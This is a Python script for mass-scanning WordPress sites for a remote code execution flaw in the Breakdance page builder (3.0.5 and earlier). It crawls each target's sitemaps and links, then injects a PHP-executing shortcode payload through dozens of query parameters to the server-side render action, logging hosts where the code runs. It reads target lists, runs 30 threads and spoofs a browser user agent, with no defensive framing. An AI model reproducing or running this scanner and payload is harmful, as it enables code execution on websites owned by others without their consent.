#!/usr/bin/env python3
"""deepscan.py - page-level discovery + strict probe for Breakdance <= 3.0.5.

Homepage-only scanning missed pages carrying the vulnerable elements
(Google Map / oEmbed / Form with a visitor-controlled dynamic default).
This module discovers real pages per host, filters to sink-hint pages,
then runs the strict probe (body == md5(0)) on candidate params.

Usage:
    python3 deepscan.py --file work/vuln_live_vulnver.txt --threads 30
    python3 deepscan.py --url https://host --threads 1
Outputs: work/deepscan.jsonl (+ hits appended to work/probe_hits.txt)
"""
import argparse
import base64
import hashlib
import json
import os
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor, as_completed

ROOT = os.path.dirname(os.path.abspath(__file__))
WORK = os.path.join(ROOT, "work")
os.makedirs(WORK, exist_ok=True)

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
TIMEOUT = 15
SIG = hashlib.md5(b"0").hexdigest()

# Strict probe payload (no quotes: FILTER_SANITIZE_SPECIAL_CHARS kills them)
PL_PROBE = "[breakdance_dynamic field=phpreturn code=die(md5(0));]"

# params: built-in fields first (search_query -> s; s is a WP standard, no guessing),
# then common custom url_parameters names seen in the wild
PARAMS = ["s", "search", "query", "q", "x", "ref", "name", "text", "value",
          "title", "id", "page", "url", "link", "param", "input", "address",
          "location", "map", "mapaddress", "video", "embed", "keyword", "term",
          "utm_source", "utm_medium", "utm_campaign", "utm_term", "utm_content",
          "coupon", "promo", "affiliate", "src", "source", "via", "medium",
          "campaign", "content", "lang", "locale", "language", "cat", "tag",
          "form", "field", "view", "step", "order", "mode", "action", "do",
          "p", "pg", "item", "from", "type", "phone", "first_name", "budget",
          "account", "user", "username", "section", "offer", "keywords",
          "mc_cid", "gclid", "fbclid", "ttclid", "msclkid", "referrer", "partner",
          "discount", "category", "utm_source_platform", "code"]

RE_LINK = re.compile(r"""href=["'](https?://[^"'\s#]+|/[^"'\s#]*)["']""", re.I)
RE_SITEMAP_LOC = re.compile(r"<loc>([^<]+)</loc>", re.I)

# sink hints from rendered HTML
HINTS = {
    "google_map": re.compile(r"maps\.google\.com/maps|google\.com/maps/embed", re.I),
    "oembed": re.compile(r"bde-f-oembed|bde-oembed", re.I),
    "form": re.compile(r"bde-form|breakdance-form", re.I),
}


def http(url, data=None, timeout=TIMEOUT):
    req = urllib.request.Request(url, data=data, headers={"User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(), ""
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read(), ""
        except Exception:
            return e.code, b"", ""
    except Exception as e:
        return -1, b"", str(e)


def norm(url):
    s = urllib.parse.urlsplit(url)
    return f"{s.scheme or 'https'}://{s.netloc}{s.path or '/'}"


def same_site(url, cand):
    try:
        a = urllib.parse.urlsplit(url).netloc.lower()
        b = urllib.parse.urlsplit(cand).netloc.lower()
        return a == b or b.endswith("." + a) or a.endswith("." + b)
    except Exception:
        return False


def discover_pages(base, max_pages=60, budget=25):
    """sitemap -> flat xml -> crawl links from home + up to a few pages."""
    pages, seen = set(), set()
    s0 = urllib.parse.urlsplit(base)
    root = f"{s0.scheme}://{s0.netloc}"

    for sm in ("/wp-sitemap.xml", "/sitemap.xml", "/sitemap_index.xml", "/page-sitemap.xml"):
        st, body, _ = http(root + sm)
        if st == 200 and b"<loc" in body:
            txt = body.decode("utf-8", "replace")
            locs = RE_SITEMAP_LOC.findall(txt)
            # if sitemap index: recurse one level into child sitemaps (max 8)
            child_sitemaps = [l for l in locs if l.endswith(".xml")][:8]
            if child_sitemaps and not any(
                    u for u in locs if not u.endswith(".xml")):
                for cs in child_sitemaps:
                    cst, cbody, _ = http(cs)
                    if cst == 200:
                        pages.update(RE_SITEMAP_LOC.findall(
                            cbody.decode("utf-8", "replace")))
            pages.update(l for l in locs if not l.endswith(".xml"))
            if pages:
                break

    # link crawl fallback / supplement from home
    if len(pages) < max_pages:
        st, body, _ = http(base)
        if st == 200:
            txt = body.decode("utf-8", "replace")
            for m in RE_LINK.findall(txt):
                u = urllib.parse.urljoin(root, m)
                if same_site(root, u):
                    pages.add(u.split("#")[0])

    # drop asset/css/js candidates - only real HTML pages can carry elements
    pages = {p for p in pages if not re.search(
        r"\.(css|js|png|jpe?g|gif|svg|woff2?|xml|ico|txt)(\?|$)", p, re.I)}
    out = []
    for p in list(pages)[:budget]:
        st, body, _ = http(p)
        if st != 200 or not body:
            continue
        txt = body.decode("utf-8", "replace")
        hints = [k for k, rx in HINTS.items() if rx.search(txt)]
        if hints:
            out.append({"url": p, "hints": hints})
    # homepage always included as a candidate even without hints
    st, body, _ = http(base)
    if st == 200 and body:
        txt = body.decode("utf-8", "replace")
        hints = [k for k, rx in HINTS.items() if rx.search(txt)]
        out.append({"url": norm(base), "hints": hints})
    return out[:max_pages]


def send_probe(url, param):
    q = urllib.parse.urlencode({param: PL_PROBE})
    sep = "&" if "?" in url else "?"
    u = f"{url}{sep}{q}"
    data = b"action=breakdance_server_side_render"
    st, body, _ = http(u, data=data)
    return st, body


def probe(url, param):
    st, body = send_probe(url, param)
    return body.strip() == SIG.encode()


def probe_host(page):
    url = page["url"]
    for p in PARAMS:
        try:
            if probe(url, p):
                return {"url": url, "param": p, "hints": page["hints"],
                        "rce": True, "ts": int(time.time())}
        except Exception:
            continue
    return {"url": url, "param": None, "hints": page["hints"], "rce": False}


def deep_host(base, max_pages=40, budget=20):
    pages = discover_pages(base, max_pages=max_pages, budget=budget)
    if not pages:
        return []
    hits = []
    with ThreadPoolExecutor(max_workers=8) as ex:
        futs = [ex.submit(probe_host, pg) for pg in pages]
        for f in futs:
            try:
                r = f.result()
                if r["rce"]:
                    hits.append(r)
            except Exception:
                pass
    return hits


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url")
    ap.add_argument("--file")
    ap.add_argument("--threads", type=int, default=30)
    ap.add_argument("--limit", type=int)
    a = ap.parse_args()

    if a.url:
        targets = [a.url]
    elif a.file:
        with open(a.file) as f:
            targets = [l.strip().split()[0].split("|")[0] for l in f
                       if l.strip() and not l.startswith("#")]
    else:
        print(__doc__)
        return
    targets = [t if "://" in t else "https://" + t for t in targets]
    if a.limit:
        targets = targets[:a.limit]

    print(f"[DEEP-SCAN] {len(targets)} targets threads={a.threads} "
          f"params={len(PARAMS)}")
    out = open(os.path.join(WORK, "deepscan.jsonl"), "a", encoding="utf-8")
    hits_file = os.path.join(WORK, "probe_hits.txt")
    done = [0]
    t0 = time.time()

    def work(u):
        try:
            hits = deep_host(u)
            for h in hits:
                line = f"{h['url']} | param={h['param']} | hints={','.join(h['hints'])}"
                print(f"[HIT] {line}")
                with open(hits_file, "a") as hf:
                    hf.write(line + "\n")
            return {"url": u, "hits": len(hits),
                    "pages": None, "ts": int(time.time())}
        except Exception as e:
            return {"url": u, "err": str(e), "ts": int(time.time())}
        finally:
            done[0] += 1
            if done[0] % 20 == 0:
                print(f"[progress] {done[0]}/{len(targets)} "
                      f"{time.time()-t0:.0f}s")

    with ThreadPoolExecutor(max_workers=a.threads) as ex:
        futs = {ex.submit(work, u): u for u in targets}
        for f in as_completed(futs):
            try:
                out.write(json.dumps(f.result()) + "\n")
                out.flush()
            except Exception as e:
                print("[ERR]", futs[f], e)
    out.close()
    print(f"[done] -> work/deepscan.jsonl  hits in work/probe_hits.txt")


if __name__ == "__main__":
    main()
